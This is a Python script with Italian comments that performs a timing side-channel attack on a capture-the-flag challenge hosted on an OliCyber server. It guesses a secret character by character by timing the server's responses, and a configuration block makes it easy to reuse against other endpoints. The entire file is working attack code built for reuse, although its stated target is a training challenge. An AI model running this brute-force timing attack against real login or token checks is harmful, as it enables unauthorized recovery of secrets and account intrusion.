import time
import string
import requests

# ================= CONFIGURAZIONE ESAME =================
URL = "http://time-is-key.challs.olicyber.it/"
METODO = "POST"                 # "POST" oppure "GET"
NOME_PARAMETRO = "flag"         # Nome del campo nel form o nell'URL (?flag=...)
LUNGHEZZA = 6                   # Imposta None se il server NON controlla la lunghezza
PADDING = "*"                   # Carattere riempitivo (non deve stare nel CHARSET)

# Decommenta solo i set di caratteri necessari per velocizzare l'attacco
CHARSET = (
    string.digits               # 0-9
    + string.ascii_lowercase    # a-z
    # + string.ascii_uppercase  # A-Z
    # + "_{}-!?"                # Simboli tipici delle flag
)

DELAY_PER_CHAR = 1.0            # Secondi di ritardo per carattere giusto (es. 1.0, 0.5, 0.2)
TOLLERANZA = 0.2                # Margine per oscillazioni della rete
TESTO_ERRORE = "Sbagliato"      # Stringa presente solo quando sbagli (oppure None)
COOKIES = {}                    # Es. {"PHPSESSID": "valore"} se serve autenticazione
MOSTRA_TENTATIVI = False        # True per stampare ogni tentativo a schermo
# ========================================================

sessione = requests.Session()
sessione.cookies.update(COOKIES)
trovata = ""
max_caratteri = LUNGHEZZA if LUNGHEZZA else 50

for pos in range(max_caratteri):
    tempo_atteso = (pos + 1) * DELAY_PER_CHAR
    carattere_trovato = False

    for c in CHARSET:
        tentativo = (trovata + c).ljust(LUNGHEZZA, PADDING) if LUNGHEZZA else (trovata + c)
        if MOSTRA_TENTATIVI:
            print(f"Provo: {tentativo}")

        inizio = time.time()
        if METODO.upper() == "POST":
            r = sessione.post(URL, data={NOME_PARAMETRO: tentativo})
        else:
            r = sessione.get(URL, params={NOME_PARAMETRO: tentativo})
        durata = time.time() - inizio

        vittoria = TESTO_ERRORE and (TESTO_ERRORE not in r.text)
        ritardo_rilevato = durata >= (tempo_atteso - TOLLERANZA)

        if vittoria or ritardo_rilevato:
            trovata += c
            carattere_trovato = True
            print(f"[+] Posizione {pos + 1}: {trovata} ({durata:.2f}s)")
            break

    # Esce se ha già vinto o se (con LUNGHEZZA = None) non ci sono più ritardi
    if not carattere_trovato or (TESTO_ERRORE and TESTO_ERRORE not in r.text):
        break

print(f"\nRisultato finale: {trovata}")
print(f"Formato flag:     flag{{{trovata}}}")